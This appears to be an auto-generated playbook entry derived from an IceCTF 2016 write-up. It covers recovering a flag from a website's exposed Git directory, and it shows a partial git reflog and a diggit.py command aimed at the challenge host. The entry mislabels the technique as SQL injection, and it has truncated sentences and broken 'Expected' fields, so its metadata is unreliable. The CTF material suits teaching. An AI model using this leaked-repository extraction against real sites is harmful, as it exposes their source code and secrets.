# IceCTF 2016 writeups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A05B5B774735225E`
> Repository: bl4de/ctf
> Original path: 2016/IceCTF/IceCTF_writeups.md
> Source: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2016/IceCTF/IceCTF_writeups.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 2016
**Difficulty:** 

## Description

John is pretty happy with himself, he just made his first website! He used all the hip and cool systems, like NginX, PHP and Git! Everyone is so happy for him, but can you get him to give you the flag? (http://exposed.vuln.icec.tf/)

## Concept

John is pretty happy with himself, he just made his first website! He used all the hip and cool systems, like NginX, PHP and Git! Everyone is so happy for him, but can you get him to give you the flag? (http://exposed.vuln.icec.tf/)

## Objective

Reproduce the documented solution for IceCTF 2016 writeups and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)

## Tools

python, file, john, git

## Phases

### exploitation: Solution

In challenge description there is a _Git_ source version control mentioned. Couple of weeks ago I did some research about how to extract informations based on revealed Git logs (https://github.com/bl4de/research/tree/master/hidden_directories_leaks#git) Also I've created simple tool to do this (and currently I am still developing one - you can take a look at it here: https://github.com/bl4de/security-tools/tree/master/diggit) So it was quite easy to find the right revision where the flag was sav

Documented artifact:
0000000000000000000000000000000000000000 fd2ac4d5260ee06f9a0e5f4808bf3862e2065fb8 James Sigurðarson  1470863392 +0000	commit (initial): initial commit
fd2ac4d5260ee06f9a0e5f4808bf3862e2065fb8 90c2cd27cabb8ec7f55941ecee004558a070ccde James Sigurðarson  1470863541 +0000	commit: gitignore
90c2cd27cabb8ec7f55941ecee004558a070ccde 971c67fd8ed67c3986844f627917c19c151d00bf James Sigurðarson  1470863629 +0000	commit: added initial app
971c67fd8ed67c3986844f627917c19c151d00bf 1f601ea8a09052234b53e2cc1bb12e4ceacbf8a6 James Sigurðarson  1470863643 +0000	commit (amend): added initial app
1f601ea8a09052234b53e2cc1bb12e4ceacbf8a6 ec95d11bb37f00fb8e17f6bdbb800124b79e3c32 James Sigurðarson  1470863652 +0000	commit (amend): added initial app
ec95d11bb37f00fb8e17f6bdbb800124b79e3c32 4de7e6fbbba6f94bc146b33bbfe6c0155f3c2fd4 James Sigurðarson  1470864424 +0000	commit: added materialize and centered page
4de7e6fbbba6f94bc146b33bbfe6c0155f3c2fd4 f521418118a088ef00fef0c3e199d30d6c7e96a

**Expected:** revealed Git logs (https://github.

### exploitation: Solution (command 2)

In challenge description there is a _Git_ source version control mentioned. Couple of weeks ago I did some research about how to extract informations based on revealed Git logs (https://github.com/bl4de/research/tree/master/hidden_directories_leaks#git) Also I've created simple tool to do this (and currently I am still developing one - you can take a look at it here: https://github.com/bl4de/security-tools/tree/master/diggit) So it was quite easy to find the right revision where the flag was sav

```bash
./diggit.py -u http://exposed.vuln.icec.tf -t /Users/bl4de/hacking/ctf/2016/IceCTF/web60 -r true -o f5674cbaacd842cfacb9f825c29f7f3e5150c7ef
```

**Expected:** revealed Git logs (https://github.

## Source

- Repository: `bl4de/ctf`
- Path: `2016/IceCTF/IceCTF_writeups.md`
- Commit: `7e48b1a697a898ac7a1e6856a91041afa529a8be`
- URL: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2016/IceCTF/IceCTF_writeups.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
